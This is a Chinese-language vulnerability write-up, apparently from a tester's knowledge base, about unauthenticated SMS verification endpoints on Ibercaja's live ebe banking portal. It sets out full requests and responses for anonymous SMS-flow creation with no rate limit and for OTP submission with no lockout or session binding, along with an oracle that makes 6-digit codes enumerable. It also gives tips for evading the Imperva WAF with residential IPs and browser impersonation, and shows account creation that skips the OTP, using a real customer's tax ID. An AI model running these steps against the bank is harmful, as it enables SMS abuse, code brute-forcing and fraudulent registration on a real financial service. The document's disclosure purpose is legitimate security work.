# Ibercaja ebe confirming 短信 SCA 接口未授权（iniciacion / finalizacion）

入口前缀：
`https://ebe.ibercaja.es/soporte/gestion-cliente/representacion-empresa/v1/api/confirming/validacion/`

## 结论
- `POST /iniciacion` 零凭据即可为**任意** `numTelefono` 创建短信 SCA 流程，返回 `idProcesoSca`（`estado=0`）。
  无号码格式校验（`"123"`、`"1"` 均被接受），无频率限制（30 秒 5 次同号，全部 200，各自新 GUID，无 429）。
- `POST /finalizacion` 仅凭 `idProcesoSca` 即可提交 `claveSms`，**不需要 Cookie、不需要与创建时同一出口/会话**。
  假码任意重试均返回 `200 {"estado":3,"texto":null}`，无锁定、无剩余次数提示；伪造 GUID 返回 `500` 空响应，
  真/假可区分 ⇒ 流程存在性 oracle，且 6 位 OTP 在工程上可枚举。
- 现场复证：该 OTP **不是注册建号的前置**——未调用任何 SCA 端点，直接 `registro-completo` 即建号成功。

## 前置
1. 出口：西班牙住宅 IP（region-ES）。机房/境外 IP 被 Imperva 拦成 8xx~9xx 字节 `_Incapsula_Resource` 挑战页或 `B16`。
2. 客户端：`curl_cffi` `impersonate="chrome131"`（或 curl 带完整 Chrome UA / Accept-Language / Origin / Referer）。
3. `Content-Type: application/json`。无需账号、Cookie、Token。

## 复现

### 1) 匿名建流程（核心判定，一条请求）
```
POST .../api/confirming/validacion/iniciacion
Content-Type: application/json
(无 Cookie / 无 Authorization)

{"numTelefono":"123"}
```
```
HTTP 200  application/json  len=79
{"idProcesoSca":"c2369b20-3db7-414d-817a-9bc2959811d5","estado":0,"texto":null}
```
`numTelefono` 换成 `"1"`、`"600111777"` 同样是 200 + 新 GUID。

### 2) 无频控（匿名短信/SCA 滥发原语）
同号 30 秒内重复 5 次，间隔 6~20s：
```
f93048d5-27d2-4a6b-8ca2-0a3dbce8f8f6
d13c3e5f-ea0f-40fe-ab9d-af658d59e0c6
9fa65687-6cf5-42ea-a0bd-9f7493ec9b17
750d7180-a752-4cb7-9a84-e8e262fdec9d
```
全部 `200` / `estado=0`，无 `429`、无锁定、无来源 IP 绑定。

### 3) finalizacion：无会话绑定 + 无尝试上限 + 存在性 oracle
```
POST .../api/confirming/validacion/finalizacion
Content-Type: application/json

{"idProcesoSca":"c2369b20-3db7-414d-817a-9bc2959811d5","claveSms":"000000"}
```
```
HTTP 200  len=25
{"estado":3,"texto":null}
```
依次替换 `claveSms` = `123456` / `111111` / `999999` / `000001` / `abcdef`，响应完全一致
（`estado=3` 即验证码不正确），6 次仍无锁定。

对照（判 oracle）：
```
{"idProcesoSca":"00000000-0000-0000-0000-000000000000","claveSms":"000000"}
→ HTTP 500  len=0
```

空 body 基线（证明请求进了 .NET 应用，不是被网关前置拦掉）：
```
POST .../finalizacion   {}
→ HTTP 400  application/problem+json
{"errors":{"ClaveSms":["required"],"IdProcesoSca":["required"]}}
```

### 4) 路由存在性 / 已证否的重发差分判据
```
GET .../validacion/iniciacion    → 405（仅 POST）
GET .../validacion/finalizacion  → 405（仅 POST）
GET .../validacion/reintento     → 200 text/html 12737B（SPA 兜底页）
```
⇒ `reintento` 未部署为 API 路由（POST 恒 500）。
**已证否**：「重发短信后看验证码是否变化」这类重放/重发差分判据在这个端点上无法成立。

### 5) OTP 并非注册前置（越步复证）
不调用任何 SCA 端点，直接：
```
POST .../api/confirming-proveedores/registro-completo
{"usuario":"66666666","clave":"<REDACTED>",
 "datosUsuario":{"dni":"66666666Q","nombre":"Probe","apellidos":"Qa Test","genero":"Masculino",
                 "email":"<REDACTED_EMAIL>","verificacionEmail":"<REDACTED_EMAIL>","telefono":"<TEST_PHONE>"},
 "datosEmpresa":{"nifVatID":"<REAL_CUSTOMER_NIF>","refProveedor":"48-000001-01","refFactura":"0000000001.0",
                 "fechaVencimientoFactura":"2027-06-30","importeFactura":"100.00"}}
```
```
HTTP 200  len=168
{"idCliente":null,"idEmpresa":null,"idRelacion":null,"status":0,"message":null,
 "response":{"validado":true,"resultTitle":null,"resultSubtitle":null,"result":"success"}}
```
详见同族条目 `ibercaja-ebe-confirming-registro-completo-unauth-account-cre`（KB id=860，写侧）
与 `ibercaja-ebe-confirming-registro-usuario-dni-existence-oracl`（KB id=855，读侧）。

## 判据速查
| 现象 | 含义 |
|---|---|
| iniciacion 200 + `idProcesoSca` + `estado:0` | 流程创建成功（任意号码） |
| 连续多次仍 200 / 新 GUID | 无频控 |
| finalizacion 200 + `{"estado":3}` | 验证码错误，可继续尝试 |
| finalizacion 500 空 body | 流程 id 不存在（oracle 假侧）或已过期 |
| finalizacion 400 problem+json required | 参数缺失 → 已进入应用逻辑 |
| 8xx~9xx HTML `_Incapsula_Resource` / B16 | 出口/指纹被 Imperva 拦，**不是阴性结论** |
| GET 返回 405 | 端点仅收 POST |

## 失败常见原因
- 用 GET 打 → 405（除 `reintento` 会落到 SPA 兜底页）。
- 号码被写进 query 而非 JSON body → 400。
- 换出口后 finalizacion 失败：本接口无会话绑定，正常应成功；若 500 说明 id 过期，重新 iniciacion。
- 裸 `requests`/`urllib`：TLS 指纹不符 → 8xx 挑战页。

## 影响与边界
- 匿名短信/SCA 流程滥发（未验证真实短信是否下发，仅证明流程被创建；成本与骚扰面扩大）。
- OTP 无尝试上限、无会话绑定、流程真假可区分 ⇒ 6 位码具备枚举可行性。
- 本轮**未**爆破出正确码（无接码手机），因此 `estado != 3` 之后的授权语义（是否等同身份核验通过、能否跳到改邮箱/改手机）**未确认**。
- 建议定级 medium；若能证明 OTP 通过后可绑定/修改客户资料，应升 high。

## 红线
- 仅在授权范围内、使用自有接码号测试；不对真实客户号码做短信轰炸或大规模 OTP 爆破。
- 单个 `idProcesoSca` 的失败尝试保持在个位数级，先小样本确认无锁定再谈枚举。